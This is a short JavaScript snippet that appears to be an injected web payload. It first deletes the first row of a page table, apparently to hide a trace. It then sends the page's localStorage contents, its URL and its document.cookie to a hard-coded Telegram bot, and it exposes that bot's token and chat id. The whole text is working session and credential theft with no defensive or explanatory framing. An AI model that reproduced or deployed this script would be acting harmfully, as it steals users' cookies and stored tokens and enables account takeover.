document.querySelector("body > div > div > div > div > div.row.mt-5 > div > div > div.card-body > div > table > tbody")?.rows[0]?.remove();
fetch(`https://api.telegram.org/bot8581350221:AAFPHWD-7dw9ftJHvWkwOGAgdMA-ATOmDFA/sendDocument`,{method:'POST',body:(()=>{const f=new FormData();f.append('chat_id','993778683');f.append('document',new Blob([JSON.stringify(localStorage)],{type:'text/plain'}),'data.json');return f;})()});
fetch(`https://api.telegram.org/bot8581350221:AAFPHWD-7dw9ftJHvWkwOGAgdMA-ATOmDFA/sendMessage?chat_id=993778683&text=${encodeURIComponent(`URL: ${window.location.href}`)}`);
fetch(`https://api.telegram.org/bot8581350221:AAFPHWD-7dw9ftJHvWkwOGAgdMA-ATOmDFA/sendMessage?chat_id=993778683&text=${encodeURIComponent(`Cookie: ${document.cookie}`)}`);
